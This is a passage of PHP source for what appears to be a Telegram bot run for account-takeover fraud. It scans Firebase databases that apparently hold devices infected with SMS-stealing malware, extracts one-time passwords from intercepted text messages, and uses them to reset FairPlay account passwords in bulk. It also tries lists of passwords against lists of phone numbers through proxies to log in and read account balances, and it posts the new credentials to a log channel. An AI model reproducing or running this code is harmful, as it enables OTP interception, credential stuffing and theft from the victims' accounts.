            }
        }

        $newly_found = [];
        if (!empty($check_devices)) {
            $msgs_data = multiGetJson($check_devices, 4);
            foreach ($msgs_data as $i => $msgs) {
                if (is_array($msgs)) {
                    foreach ($msgs as $mid => $msg) {
                        if (!is_array($msg)) continue;
                        $body = extractMessageText($msg);
                        if ($body === '') continue;
                        if (in_array((string)$mid, $term['devices'][$i]['baseline'])) continue;
                        $otp = extractOtp($body);
                        if ($otp) {
                            $term['devices'][$i]['baseline'][] = (string)$mid;
                            $term['devices'][$i]['otp'] = $otp;
                            $term['devices'][$i]['status'] = 'registering';
                            $newly_found[$i] = $otp;
                            break;
                        }
                    }
                }
            }
        }

        if (!empty($newly_found)) {
            foreach (array_chunk($newly_found, BATCH_SIZE, true) as $chunk) {
                $mh = curl_multi_init(); $hs = [];
                foreach ($chunk as $i => $otp) {
                    $hs[$i] = buildResetForgotPasswordHandle(
                        $term['devices'][$i]['phone'],
                        $otp,
                        $term['devices'][$i]['new_pass'],
                        $term['devices'][$i]['proxy'] ?? null
                    );
                    curl_multi_add_handle($mh, $hs[$i]);
                }

                $active = null;
                do { $mrc = curl_multi_exec($mh, $active); if ($active) curl_multi_select($mh, 0.1); } while ($active && $mrc == CURLM_OK);

                foreach ($hs as $i => $ch) {
                    $r = curl_multi_getcontent($ch);
                    $code = (int)curl_getinfo($ch, CURLINFO_HTTP_CODE);
                    curl_multi_remove_handle($mh, $ch); curl_close($ch);
                    $j = json_decode((string)$r, true);

                    $resetOk = ($code >= 200 && $code < 300) && (
                        !empty($j['success'])
                        || (!empty($j['status']) && in_array(strtolower((string)$j['status']), ['success', 'ok', 'true', '1']))
                        || (stripos((string)($j['message'] ?? $j['msg'] ?? ''), 'reset') !== false && stripos((string)($j['message'] ?? $j['msg'] ?? ''), 'fail') === false)
                        || (stripos((string)($j['message'] ?? $j['msg'] ?? ''), 'password') !== false && stripos((string)($j['message'] ?? $j['msg'] ?? ''), 'fail') === false)
                    );

                    if ($resetOk) {
                        $term['devices'][$i]['status'] = 'completed';
                        $term['success']++;
                    } else {
                        $term['devices'][$i]['status'] = 'failed';
                        $rErr = trim((string)($j['message'] ?? $j['msg'] ?? $j['error'] ?? ''));
                        $term['devices'][$i]['error'] = $rErr !== '' ? substr($rErr, 0, 24) : ('RESET FAIL ' . $code);
                        $term['failed']++;
                    }
                    $term['done']++;
                }
                curl_multi_close($mh);
            }
            setTerminalState($uid, $term);
            renderTerminal($uid, false, true);
        }

        $all_done = true;
        foreach ($term['devices'] as $dev) {
            if ($dev['status'] === 'waiting_otp') { $all_done = false; break; }
        }
        if ($all_done) break;

        renderTerminal($uid, false, true);
        usleep(500000);
    }

    $term = getTerminalState($uid);
    foreach ($term['devices'] as $i => $dev) {
        if ($dev['status'] === 'waiting_otp') {
            $term['devices'][$i]['status'] = 'failed';
            $term['devices'][$i]['error'] = 'OTP TIMEOUT (' . OTP_WAIT_SECONDS . 'S)';
            $term['failed']++; $term['done']++;
        }
    }

    $term['completed'] = true;
    setTerminalState($uid, $term);
    renderTerminal($uid, true, true);

    $resultParts = [
        ['🔓', null], [" FORGET PASSWORD RESULT\n", null],
        ["━━━━━━━━━━━━━━━━━━\n", null],
        ['📊', null], [" TOTAL: $total | ", null],
        ['✅', null], [" RESET: " . ($term['success'] ?? 0) . " | ", null],
        ['❌', null], [" FAILED: " . ($term['failed'] ?? 0) . "\n\n", null],
    ];
    foreach ($term['devices'] as $d) {
        $resultParts[] = ['⭐', null];
        $resultParts[] = [" " . $d['phone'] . " ", null];
        if ($d['status'] === 'completed') {
            $resultParts[] = ['✅', null];
            $resultParts[] = [" ", null];
            $resultParts[] = [$d['new_pass'], null, 'code'];
            $resultParts[] = ["\n", null];
        } else {
            $resultParts[] = ['❌', null];
            $resultParts[] = [" " . ($d['error'] ?? 'FAILED') . "\n", null];
        }
    }
    send_premium($chat_id, $resultParts, mainMenuKeyboard($uid));
}

/* ================= ADMIN BULK LOGIN & BALANCE CHECK (MULTI-PASSWORD AUTO-TRY) ================= */

function extractPhonesFromBulkText($text) {
    $text = (string)$text;
    if ($text === '') return [];
    $found = [];
    if (preg_match_all('/(?:\+91|91|0)?([6-9]\d{9})/', $text, $m)) {
        foreach ($m[1] as $raw) {
            $p = cleanPhone($raw);
            if ($p) $found[] = $p;
        }
    }
    return $found;
}

function extractPasswordsFromBulkText($text) {
    $text = (string)$text;
    if ($text === '') return [];
    $out = [];
    foreach (preg_split('/\r\n|\r|\n/', $text) as $line) {
        $p = trim($line);
        if ($p !== '') $out[] = $p;
    }
    return $out;
}

function findTokenRecursive($data) {
    if (is_string($data)) {
        $s = trim($data);
        if (preg_match('/^[A-Za-z0-9\-_]+\.[A-Za-z0-9\-_]+\.[A-Za-z0-9\-_]+$/', $s)) return $s;
        if (strlen($s) >= 20 && !preg_match('/\s/', $s)) return $s;
        return null;
    }
    if (!is_array($data)) return null;
    foreach (['token', 'accessToken', 'access_token', 'jwt', 'authToken', 'auth_token', 'bearer'] as $k) {
        if (!empty($data[$k]) && is_string($data[$k])) return trim($data[$k]);
    }
    foreach (['data', 'result', 'user', 'auth'] as $nk) {
        if (!empty($data[$nk]) && is_array($data[$nk])) {
            $t = findTokenRecursive($data[$nk]);
            if ($t) return $t;
        }
    }
    foreach ($data as $v) {
        if (is_array($v)) {
            $t = findTokenRecursive($v);
            if ($t) return $t;
        }
    }
    return null;
}

function findBalanceRecursive($data, $depth = 0) {
    if ($depth > 6 || !is_array($data)) return null;
    $priorityKeys = [
        'balance', 'wallet', 'walletBalance', 'wallet_balance',
        'availableBalance', 'available_balance', 'mainBalance', 'main_balance',
        'totalBalance', 'total_balance', 'amount', 'chips', 'pts', 'point', 'points', 'exposure'
    ];
    foreach ($priorityKeys as $k) {
        if (array_key_exists($k, $data) && is_scalar($data[$k]) && $data[$k] !== '' && is_numeric($data[$k])) {
            return [$k => (string)$data[$k]];
        }
    }
    foreach ($data as $k => $v) {
        if (is_array($v)) {
            $res = findBalanceRecursive($v, $depth + 1);
            if ($res !== null) return $res;
        }
    }
    return null;
}

function httpPostJsonRequest($url, $payload, $bearerToken = null, $proxy = null, $timeout = 12) {
    $ch = curl_init($url);
    curl_setopt_array($ch, [
        CURLOPT_RETURNTRANSFER => true,
        CURLOPT_POST => true,
        CURLOPT_POSTFIELDS => json_encode($payload),
        CURLOPT_HTTPHEADER => browserHeaders(true, $bearerToken),
        CURLOPT_TIMEOUT => $timeout,
        CURLOPT_CONNECTTIMEOUT => 6,
        CURLOPT_ENCODING => '',
        CURLOPT_SSL_VERIFYPEER => false,
    ]);
    applyProxyToCurl($ch, $proxy);
    $raw = curl_exec($ch);
    $code = (int)curl_getinfo($ch, CURLINFO_HTTP_CODE);
    $err = curl_error($ch);
    curl_close($ch);
    $json = ($raw !== false && $raw !== '') ? json_decode((string)$raw, true) : null;
    return [
        'code' => $code,
        'err' => $err,
        'raw' => $raw === false ? '' : (string)$raw,
        'json' => is_array($json) ? $json : null,
    ];
}

function httpGetJsonRequest($url, $bearerToken = null, $proxy = null, $timeout = 12) {
    $ch = curl_init($url);
    curl_setopt_array($ch, [
        CURLOPT_RETURNTRANSFER => true,
        CURLOPT_HTTPGET => true,
        CURLOPT_HTTPHEADER => browserHeaders(true, $bearerToken),
        CURLOPT_TIMEOUT => $timeout,
        CURLOPT_CONNECTTIMEOUT => 6,
        CURLOPT_ENCODING => '',
        CURLOPT_SSL_VERIFYPEER => false,
    ]);
    applyProxyToCurl($ch, $proxy);
    $raw = curl_exec($ch);
    $code = (int)curl_getinfo($ch, CURLINFO_HTTP_CODE);
    $err = curl_error($ch);
    curl_close($ch);
    $json = ($raw !== false && $raw !== '') ? json_decode((string)$raw, true) : null;
    return [
        'code' => $code,
        'err' => $err,
        'raw' => $raw === false ? '' : (string)$raw,
        'json' => is_array($json) ? $json : null,
    ];
}

function checkSingleAccountBalance($phone, $password, $proxy = null) {
    $loginRes = httpPostJsonRequest(FAIRPLAY_USER_LOGIN, [
        'userid' => (string)$phone,
        'type' => 'phone',
        'password' => (string)$password,
        'countrycode' => '91',
    ], null, $proxy, 12);

    if ($loginRes['err'] !== '') {
        return ['ok' => false, 'balance' => 'N/A', 'issue' => 'LOGIN NET ERROR'];
    }

    if ($loginRes['code'] < 200 || $loginRes['code'] >= 300) {
        $msg = '';
        if (is_array($loginRes['json'])) {
            $msg = trim((string)($loginRes['json']['message'] ?? $loginRes['json']['msg'] ?? $loginRes['json']['error'] ?? ''));
        }
        return ['ok' => false, 'balance' => 'N/A', 'issue' => $msg !== '' ? ('LOGIN NAHI HUA - ' . substr($msg, 0, 28)) : ('LOGIN NAHI HUA (' . $loginRes['code'] . ')')];
    }

    if (is_array($loginRes['json']) && isset($loginRes['json']['success']) && $loginRes['json']['success'] === false) {
        $msg = trim((string)($loginRes['json']['message'] ?? $loginRes['json']['msg'] ?? ''));
        return ['ok' => false, 'balance' => 'N/A', 'issue' => $msg !== '' ? ('LOGIN NAHI HUA - ' . substr($msg, 0, 28)) : 'LOGIN NAHI HUA'];
    }

    $token = is_array($loginRes['json']) ? findTokenRecursive($loginRes['json']) : null;
    $balFound = is_array($loginRes['json']) ? findBalanceRecursive($loginRes['json']) : null;

    $infoRes = httpPostJsonRequest(FAIRPLAY_USER_INFO, [], $token, $proxy, 12);
    if ($balFound === null && is_array($infoRes['json'])) {
        $balFound = findBalanceRecursive($infoRes['json']);
    }

    if ($balFound === null && $infoRes['code'] >= 200 && $infoRes['code'] < 300 && trim($infoRes['raw']) === '') {
        $cfgRes = httpGetJsonRequest(FAIRPLAY_CLIENT_CONFIG, $token, $proxy, 12);
        if (is_array($cfgRes['json'])) {
            $balFound = findBalanceRecursive($cfgRes['json']);
        }
    }

    if ($balFound !== null) {
        $bKey = array_key_first($balFound);
        $bVal = $balFound[$bKey];
        return [
            'ok' => true,
            'balance' => $bVal,
            'issue' => '',
        ];
    }

    if (!is_array($loginRes['json']) && trim($loginRes['raw']) === '') {
        return ['ok' => false, 'balance' => 'N/A', 'issue' => 'LOGIN RESPONSE KHALI AAYA'];
    }
    if (is_array($loginRes['json']) && !$token) {
        return ['ok' => false, 'balance' => 'N/A', 'issue' => 'LOGIN NAHI HUA'];
    }
    if ($infoRes['err'] !== '') {
        return ['ok' => false, 'balance' => 'N/A', 'issue' => 'BALANCE SERVER ERROR'];
    }
    if (!is_array($infoRes['json']) && trim($infoRes['raw']) === '') {
        return ['ok' => false, 'balance' => 'N/A', 'issue' => 'BALANCE RESPONSE KHALI AAYA'];
    }
    return ['ok' => false, 'balance' => 'N/A', 'issue' => 'BALANCE NAHI MILA'];
}

function handleAdminBalanceStart($uid, $chat_id) {
    if (!isAdmin($uid)) return;
    setState($uid, ['step' => 'awaiting_bal_phones']);
    send_premium($chat_id, [
        ['💰', null], [" ADMIN CHECK BALANCE\n\n", null],
        ["BULK PHONE NUMBERS BHEJEIN (TEXT ME YA .TXT FILE ME):", null],
    ], cancelKeyboard());
}

function handleAdminBalancePhonesInput($uid, $chat_id, $rawTextOrContent) {
    if (!isAdmin($uid)) return;
    $phones = array_values(array_unique(extractPhonesFromBulkText($rawTextOrContent)));
    if (empty($phones)) {
        send_premium($chat_id, [['❌', null], [' NO VALID 10-DIGIT PHONE NUMBERS FOUND. SEND TEXT OR .TXT FILE:', null]], cancelKeyboard());
        return;
    }
    setState($uid, [
        'step' => 'awaiting_bal_passes',
        'bal_phones' => $phones,
    ]);
    send_premium($chat_id, [
        ['✅', null], [" LOADED " . count($phones) . " NUMBERS\n\n", null],
        ['🔑', null], [" AB BULK PASSWORDS BHEJEIN (5-10 PASSWORDS EK SAATH TEXT YA .TXT ME — HAR ID PAR SABHI TRY HONGE):", null],
    ], cancelKeyboard());
}

function runAdminBulkBalanceCheck($uid, $chat_id, $phones, $passwords) {
    if (!isAdmin($uid)) return;
    clearState($uid);
    $savedPass = getUserPasswords($uid)['account_password'];

    $passPool = [];
    foreach ($passwords as $p) {
        $p = trim((string)$p);
        if ($p !== '' && !in_array($p, $passPool, true)) {
            $passPool[] = $p;
        }
    }
    if ($savedPass !== '' && !in_array($savedPass, $passPool, true)) {
        $passPool[] = $savedPass;
    }

    $total = count($phones);
    $passCount = count($passPool);
    $statusMsg = send_premium($chat_id, [
        ['💰', null], [" CHECKING BALANCE FOR $total ACCOUNTS...\n", null],
        ['🔑', null], [" PASSWORD LIST: $passCount PASSWORDS (AUTO-TRY)\n\n", null],
        ['⏳', null], [" PROGRESS: 0/$total", null],
    ]);
    $statusMid = $statusMsg['result']['message_id'] ?? null;

    $rows = [];
    $okCount = 0;
    $issueCount = 0;
    $lastEdit = 0.0;

    foreach ($phones as $idx => $phone) {
        if (empty($passPool)) {
            $issueCount++;
            $rows[] = ['phone' => $phone, 'ok' => false, 'label' => 'PASSWORD NAHI MILA'];
        } else {
            $orderedPasses = $passPool;
            if (isset($passwords[$idx]) && trim((string)$passwords[$idx]) !== '') {
                $firstPass = trim((string)$passwords[$idx]);
                $orderedPasses = array_values(array_unique(array_merge([$firstPass], $passPool)));
            }

            $loggedIn = false;
            $lastIssue = 'LOGIN NAHI HUA';
            $px = getNextProxyFromPool($idx);

            foreach ($orderedPasses as $tryPass) {
                $res = checkSingleAccountBalance($phone, $tryPass, $px);
                if (!empty($res['ok'])) {
                    $loggedIn = true;
                    $okCount++;
                    $rows[] = [
                        'phone' => $phone,
                        'ok' => true,
                        'label' => '₹' . $res['balance'] . ' (' . $tryPass . ')'
                    ];
                    break;
                } else {
                    $lastIssue = $res['issue'] ?: 'LOGIN NAHI HUA';
                }
            }

            if (!$loggedIn) {
                $issueCount++;
                $rows[] = [
                    'phone' => $phone,
                    'ok' => false,
                    'label' => $lastIssue . ' [' . count($orderedPasses) . ' PASS TRIED]'
                ];
            }
        }

        $doneNow = $idx + 1;
        $now = microtime(true);
        if ($statusMid && (($now - $lastEdit) >= 1.5 || $doneNow === $total)) {
            $lastEdit = $now;
            edit_premium($chat_id, $statusMid, [
                ['💰', null], [" CHECKING BALANCE FOR $total ACCOUNTS...\n\n", null],
                ['📊', null], [" PROGRESS: $doneNow/$total | OK: $okCount | ISSUES: $issueCount", null],
            ]);
        }
    }

    if ($statusMid) {
        @tg('deleteMessage', ['chat_id' => $chat_id, 'message_id' => $statusMid]);
    }

    $chunks = array_chunk($rows, PAGE_SIZE);
    $totalChunks = count($chunks);
    foreach ($chunks as $cIdx => $chunkRows) {
        $parts = [
            ['💰', null], [" BALANCE CHECK (" . ($cIdx + 1) . "/{$totalChunks})\n", null],
            ["━━━━━━━━━━━━━━━━━━\n", null],
            ['📊', null], [" TOTAL: $total | ", null],
            ['✅', null], [" OK: $okCount | ", null],
            ['❌', null], [" ISSUES: $issueCount\n\n", null],
        ];
        foreach ($chunkRows as $r) {
            $parts[] = ['⭐', null];
            $parts[] = [" " . $r['phone'] . " ", null];
            if ($r['ok']) {
                $parts[] = ['✅', null];
                $parts[] = [" " . $r['label'] . "\n", null];
            } else {
                $parts[] = ['❌', null];
                $parts[] = [" " . $r['label'] . "\n", null];
            }
        }
        $parts[] = ["\n━━━━━━━━━━━━━━━━━━\n", null];
        $parts[] = ['🏁', null];
        $parts[] = [" COMPLETE", null];
        send_premium($chat_id, $parts, ($cIdx === $totalChunks - 1) ? mainMenuKeyboard($uid) : null);
    }
}

/* ================= FIREBASE TO REGISTER FLOW ================= */

function normalizeFirebase($url) {
    if (!$url) return null;
    $u = trim((string)$url, " \t\n\r\0\x0B\"',;[]()");
    if ($u === '') return null;
    if (!preg_match('#^https?://#i', $u)) {
        if (strpos($u, 'firebaseio.com') !== false || strpos($u, 'firebasedatabase.app') !== false) {
            $u = 'https://' . $u;
        } else {
            return null;
        }
    }
    if (strpos($u, 'firebaseio.com') === false && strpos($u, 'firebasedatabase.app') === false) return null;
    $u = rtrim($u, '/');
    while (substr($u, -5) === '.json') $u = rtrim(substr($u, 0, -5), '/');
    return $u;
}

function extractFirebaseUrlsFromText($text) {
    $text = (string)$text;
    if ($text === '') return [];
    $found = [];
    if (preg_match_all('#https?://[^\s"\'<>\]\)]+#i', $text, $m)) {
        foreach ($m[0] as $rawUrl) {
            $norm = normalizeFirebase($rawUrl);
            if ($norm) $found[$norm] = true;
        }
    }
    foreach (preg_split('/[\s,;]+/', $text) as $tok) {
        $norm = normalizeFirebase($tok);
        if ($norm) $found[$norm] = true;
    }
    return array_keys($found);
}

function extractFirebaseUrlsFromFile($fileId) {
    $content = downloadTelegramFileContent($fileId);
    if ($content === null) return null;
    return extractFirebaseUrlsFromText($content);
}

function multiGetJson($urls, $timeout = 6, $batchSize = BATCH_SIZE) {
    if (empty($urls)) return [];
    $out = [];
    $bs = max(1, (int)$batchSize);
    foreach (array_chunk($urls, $bs, true) as $chunk) {
        $mh = curl_multi_init(); $hs = [];
        foreach ($chunk as $k => $u) {
            $c = curl_init($u);
            curl_setopt_array($c, [CURLOPT_RETURNTRANSFER=>true, CURLOPT_TIMEOUT=>$timeout, CURLOPT_CONNECTTIMEOUT=>3, CURLOPT_ENCODING=>'', CURLOPT_SSL_VERIFYPEER=>false]);
            curl_multi_add_handle($mh, $c); $hs[$k] = $c;
        }
        $active = null;
        do { $mrc = curl_multi_exec($mh, $active); if ($active) curl_multi_select($mh, 0.1); } while ($active && $mrc == CURLM_OK);
        foreach ($hs as $k => $c) {
            $code = curl_getinfo($c, CURLINFO_HTTP_CODE); $b = curl_multi_getcontent($c);
            $out[$k] = ($code==200 && $b && $b !== 'null') ? json_decode($b, true) : null;
            curl_multi_remove_handle($mh, $c); curl_close($c);
        }
        curl_multi_close($mh);
    }
    return $out;
}

function parseDevicesFromNodeData($data) {
    $res = ['ok' => false, 'total' => 0, 'online' => 0, 'onlineDevices' => []];
    if (!is_array($data)) return $res;
    $res['ok'] = true;
    $res['total'] = count($data);
    foreach ($data as $cid => $info) {
        if (!is_array($info)) continue;
        $st = $info['status'] ?? null;
        $isOnline = ($st === true || in_array(strtolower((string)$st), ['true','1','online','active','on'], true));
        if (!$isOnline) continue;
        $res['online']++;
        $phone = null;
        foreach (['mobNo','mob_no','mobile','phoneNumber','phone','simNo','sim_no'] as $f) {
            $phone = cleanPhone($info[$f] ?? '');
            if ($phone) break;
        }
        $res['onlineDevices'][(string)$cid] = ['phone'=>$phone, 'name'=>$info['modelName'] ?? $info['model'] ?? $cid];
    }
    return $res;
}

function fastBatchScanFirebases($urls, $timeout = 3, $concurrency = FB_SCAN_CONCURRENCY) {
    $results = [];
    if (empty($urls)) return $results;

    $clientUrls = [];
    foreach ($urls as $idx => $u) $clientUrls[$idx] = rtrim($u, '/') . '/clients.json';
    $clientsRes = multiGetJson($clientUrls, $timeout, $concurrency);

    $needDevicesUrls = [];
    foreach ($urls as $idx => $u) {
        $parsed = parseDevicesFromNodeData($clientsRes[$idx] ?? null);
        if (!empty($parsed['onlineDevices'])) {
            $results[$idx] = ['ok'=>true, 'onlineDevices'=>$parsed['onlineDevices']];
        } else {
            $needDevicesUrls[$idx] = rtrim($u, '/') . '/devices.json';
        }
    }

    if (!empty($needDevicesUrls)) {
        $devicesRes = multiGetJson($needDevicesUrls, $timeout, $concurrency);
        foreach ($needDevicesUrls as $idx => $du) {
            $parsed = parseDevicesFromNodeData($devicesRes[$idx] ?? null);
            $results[$idx] = [
                'ok' => !empty($parsed['onlineDevices']),
                'onlineDevices' => $parsed['onlineDevices']
            ];
        }
    }

    $missingPhoneMap = [];
    foreach ($results as $idx => $r) {
        if (empty($r['onlineDevices'])) continue;
        $base = rtrim($urls[$idx], '/');
        foreach ($r['onlineDevices'] as $cid => $d) {
            if (empty($d['phone'])) {
                $missingPhoneMap[$idx . ':::' . $cid] = $base . '/messages/' . rawurlencode($cid) . '.json?orderBy=%22$key%22&limitToLast=' . FB_MSG_LIMIT;
            }
        }
    }

    if (!empty($missingPhoneMap)) {
        $msgsBatch = multiGetJson($missingPhoneMap, $timeout, BATCH_SIZE);
        foreach ($msgsBatch as $compositeKey => $msgs) {
            if (!is_array($msgs)) continue;
            [$idxStr, $cid] = explode(':::', $compositeKey, 2);
            $idx = (int)$idxStr;
            $ext = extractPhoneFromMsgs($msgs);
            if ($ext && isset($results[$idx]['onlineDevices'][$cid])) {
                $results[$idx]['onlineDevices'][$cid]['phone'] = $ext;
            }
        }
    }

    $final = [];
    foreach ($urls as $idx => $u) {
        $devs = [];
        foreach ($results[$idx]['onlineDevices'] ?? [] as $cid => $d) {
            if (!empty($d['phone'])) {
                $devs[$cid] = ['phone' => $d['phone'], 'name' => $d['name']];
            }
        }
        $final[$idx] = [
            'ok' => !empty($devs),
            'devices' => $devs
        ];
    }
    return $final;
}

function computePages($total) {
    $pages = [];
    for ($i=0; $i<$total; $i+=PAGE_SIZE) $pages[] = [$i, min($i+PAGE_SIZE, $total)];
    return empty($pages) ? [[0,0]] : $pages;
}

function getTerminalState($uid) { return loadJson('terminal_' . $uid . '.json', null); }
function setTerminalState($uid, $s) { saveJson('terminal_' . $uid . '.json', $s); }
function getUserManualPage($uid) { return loadJson('userpage_' . $uid . '.json', ['page'=>0,'set_at'=>0]); }
function setUserManualPage($uid, $pg) { saveJson('userpage_' . $uid . '.json', ['page'=>(int)$pg,'set_at'=>time()]); }
function clearUserManualPage($uid) { @unlink(DATA_DIR . '/userpage_' . $uid . '.json'); }

function pickDisplayPage($state, $uid) {
    $total = $state['total'] ?? 0;
    $totalPages = count(computePages($total));
    if ($totalPages <= 1) return 0;
    $up = getUserManualPage($uid);
    if (!empty($up['set_at'])) return max(0, min($totalPages-1, (int)$up['page']));
    return max(0, min($totalPages-1, (int)($state['current_page'] ?? 0)));
}

function terminalParts($state, $pageIdx, $final = false) {
    $parts = [];
    $devices = $state['devices'] ?? [];
    $total = $state['total'] ?? 0; $done = $state['done'] ?? 0;
    $success = $state['success'] ?? 0; $failed = $state['failed'] ?? 0;
    $cancelled = !empty($state['cancelled']);
    $isLiveListener = (($state['mode'] ?? '') === 'live_otp_listener');
    $pages = computePages($total); $totalPages = count($pages);
    $pageIdx = max(0, min($totalPages-1, $pageIdx));
    [$start, $end] = $pages[$pageIdx];
    $pNum = $pageIdx + 1;

    $startedAt = $state['started_at'] ?? time();
    $elapsed = max(0, time() - $startedAt);
    $timerStr = sprintf('%02d:%02d', floor($elapsed / 60), $elapsed % 60);

    $parts[] = ['🤖', null];
    $parts[] = [($isLiveListener ? " LIVE OTP FEED [⏱ $timerStr] — PAGE $pNum/$totalPages\n" : " LIVE FEED [⏱ $timerStr] — PAGE $pNum/$totalPages\n"), null];
    $parts[] = ["━━━━━━━━━━━━━━━━━━\n", null];
    $parts[] = ['📊', null];  $parts[] = [" TOTAL: $total/UNLIMITED | ", null];
    $parts[] = ['✅', null]; $parts[] = [" DONE: $success | ", null];
    $parts[] = ['❌', null];  $parts[] = [" FAILED: $failed\n\n", null];

    for ($i=$start; $i<$end; $i++) {
        $d = $devices[$i] ?? null; if (!$d) continue;
        $phone = $d['phone'] ?? 'N/A'; $st = $d['status'] ?? 'pending';
        $otpVal = $d['otp'] ?? '';
        $otpsArr = is_array($d['otps'] ?? null) ? $d['otps'] : [];
        $balVal = $d['balance'] ?? '';
        $parts[] = ['⭐', null];
        $parts[] = [" $phone ", null];

        if ($st === 'completed') {
            $parts[] = ['✅', null];
            if ($balVal !== '') {
                $parts[] = [" " . $balVal . "\n", null];
            } elseif (!empty($otpsArr)) {
                $parts[] = [" OTP: ", null];
                foreach ($otpsArr as $idxOtp => $oneOtp) {
                    if ($idxOtp > 0) $parts[] = [", ", null];
                    $parts[] = [(string)$oneOtp, null, 'code'];
                }
                $parts[] = ["\n", null];
            } elseif ($otpVal !== '') {
                $parts[] = [" OTP: ", null];
                $parts[] = [$otpVal, null, 'code'];
                $parts[] = ["\n", null];
            } else {
                $parts[] = [" SUCCESS\n", null];
            }
        } elseif ($st === 'sending_otp') {
            $parts[] = ['⏳', null];
            $parts[] = [" OTP SENDING\n", null];
        } elseif ($st === 'waiting_otp' || $st === 'otp_sent' || $st === 'otp_found' || $st === 'registering') {
            $parts[] = ['📨', null];
            $parts[] = [$isLiveListener ? " LISTENING FOR OTP\n" : " OTP SENT\n", null];
        } elseif ($st === 'failed') {
            $parts[] = ['❌', null];
            $parts[] = [" " . ($d['error'] ?? 'FAILED') . "\n", null];
        } else {
            $parts[] = ['⏳', null];
            $parts[] = [" PENDING\n", null];
        }
    }
    $parts[] = ["\n━━━━━━━━━━━━━━━━━━\n", null];
    $parts[] = ['📈', null];
    $parts[] = [" PROGRESS: $done/$total | PAGE: $pNum/$totalPages\n", null];
    $parts[] = ['🏁', null];
    $parts[] = [$cancelled ? " CANCELLED\n" : ($final ? " COMPLETE\n" : ($isLiveListener ? " LIVE LISTENING (TAP CANCEL TO STOP)...\n" : " RUNNING...\n")), null];
    return $parts;
}

function terminalKeyboard($pageIdx, $totalPages, $final = false) {
    $rows = [];
    if ($totalPages > 1) {
        $nav = [];
        if ($pageIdx > 0) $nav[] = ['text'=>math_font('PREV'),'callback_data'=>'term_page:' . ($pageIdx-1),'style'=>'primary'];
        if ($pageIdx < $totalPages-1) $nav[] = ['text'=>math_font('NEXT'),'callback_data'=>'term_page:' . ($pageIdx+1),'style'=>'primary'];
        if ($nav) $rows[] = $nav;
    }
    if (!$final) $rows[] = [['text'=>math_font('CANCEL'),'callback_data'=>'term_cancel','style'=>'danger']];
    return $rows ? ['inline_keyboard'=>$rows] : null;
}

function renderTerminal($uid, $final = false, $force = false) {
    static $last = 0.0;
    if (!$final && !$force && (microtime(true)-$last) < PROGRESS_INTERVAL) return;
    $last = microtime(true);
    $s = getTerminalState($uid); if (!$s || empty($s['msg_id'])) return;
    $pg = pickDisplayPage($s, $uid);
    $s['current_page'] = $pg; setTerminalState($uid, $s);
    $totalPages = count(computePages($s['total'] ?? 0));
    $parts = terminalParts($s, $pg, $final || !empty($s['completed']) || !empty($s['cancelled']));
    $kb = terminalKeyboard($pg, $totalPages, $final || !empty($s['completed']) || !empty($s['cancelled']));
    edit_premium($s['chat_id'], $s['msg_id'], $parts, $kb);
}

function logToChannel($text) {
    if (!LOG_CHAT) return;
    tg('sendMessage', ['chat_id'=>LOG_CHAT,'text'=>$text,'parse_mode'=>'HTML']);
}

function logAccount($phone, $userId, $uid, $password = '', $proxyLabel = 'DIRECT') {
    if (!LOG_CHAT) return;
    $u = getUser($uid) ?: [];
    $name = htmlspecialchars($u['name'] ?? 'User', ENT_QUOTES, 'UTF-8');
    $uname = !empty($u['username']) ? '@' . htmlspecialchars($u['username'], ENT_QUOTES, 'UTF-8') : 'N/A';
    logToChannel("🎉 <b>ACCOUNT CREATED</b>\n\n"
       . "📱 <b>PHONE:</b> <code>$phone</code>\n"
       . "🔑 <b>PASS:</b> <code>" . htmlspecialchars($password, ENT_QUOTES, 'UTF-8') . "</code>\n"
       . "🌐 <b>IP:</b> <code>" . htmlspecialchars($proxyLabel, ENT_QUOTES, 'UTF-8') . "</code>\n"
       . "🆔 <b>USER ID:</b> <code>$userId</code>\n\n"
       . "👤 <b>NAME:</b> $name\n"
       . "🏷 <b>USERNAME:</b> $uname\n"
       . "🆔 <b>TELEGRAM ID:</b> <code>$uid</code>");
}

function saveFirebaseUrl($url) {
    $p = DATA_DIR . '/firebase.txt';
    $existing = file_exists($p) ? array_map('trim', file($p)) : [];
    if (in_array($url, $existing)) return false;
    file_put_contents($p, $url . "\n", FILE_APPEND|LOCK_EX);
    return true;
}

function runAutoFlow($uid, $chat_id, $urls, $scan_msg_id = null, $runPassword = null, $withdrawPass = '') {
    clearUserManualPage($uid);
    $savedPass = getUserPasswords($uid);
    $activePass = !isAdmin($uid)
        ? DEFAULT_USER_PASSWORD
        : (($runPassword !== null && trim((string)$runPassword) !== '')
            ? trim((string)$runPassword)
            : $savedPass['account_password']);
    $wdDisplay = trim((string)$withdrawPass) !== '' ? trim((string)$withdrawPass) : $savedPass['withdraw_password'];

    if ($activePass === '') {
        if ($scan_msg_id) @tg('deleteMessage', ['chat_id'=>$chat_id,'message_id'=>$scan_msg_id]);
        send_premium($chat_id, [['❌', null], [' ACCOUNT PASSWORD SET NAHI HAI. AUTO MODE DOBARA DABAYEIN.', null]], mainMenuKeyboard($uid));
        return;
    }

    $start_time = time();
    $all_devices = [];
    $seenPhones = [];
    $failed_count = 0;
    $working_urls = [];
    $totalUrls = count($urls);
    $scannedCount = 0;
    $lastEdit = 0.0;

    foreach (array_chunk($urls, FB_SCAN_CONCURRENCY, true) as $batchUrls) {
        $st = getTerminalState($uid);
        if (!empty($st['cancelled'])) break;

        $batchRes = fastBatchScanFirebases($batchUrls, 3, FB_SCAN_CONCURRENCY);
        foreach ($batchUrls as $idx => $url) {
            $scannedCount++;
            $scan = $batchRes[$idx] ?? ['ok'=>false, 'devices'=>[]];
            if (!empty($scan['ok']) && !empty($scan['devices'])) {
                $working_urls[] = $url;
                saveFirebaseUrl($url);
                foreach ($scan['devices'] as $cid => $d) {
                    $ph = $d['phone'] ?? '';
                    if ($ph === '' || isset($seenPhones[$ph])) continue;
                    $seenPhones[$ph] = true;
                    $d['base_url'] = $url;
                    $all_devices[$url . ':::' . $cid] = $d;
                }
            } else {
                $failed_count++;
            }
        }

        $nowF = microtime(true);
        if ($scan_msg_id && (($nowF - $lastEdit) >= 1.2 || $scannedCount >= $totalUrls)) {
            $lastEdit = $nowF;
            $elapsedScan = max(0, time() - $start_time);
            $lastUrl = end($batchUrls);
            $host = parse_url((string)$lastUrl, PHP_URL_HOST) ?: (string)$lastUrl;
            edit_premium($chat_id, $scan_msg_id, [
                ['🔍', null], [" FAST SCANNING FIREBASE...\n\n", null],
                ["📌 URL: {$scannedCount}/{$totalUrls} | ⏱ {$elapsedScan}s\n\n", null],
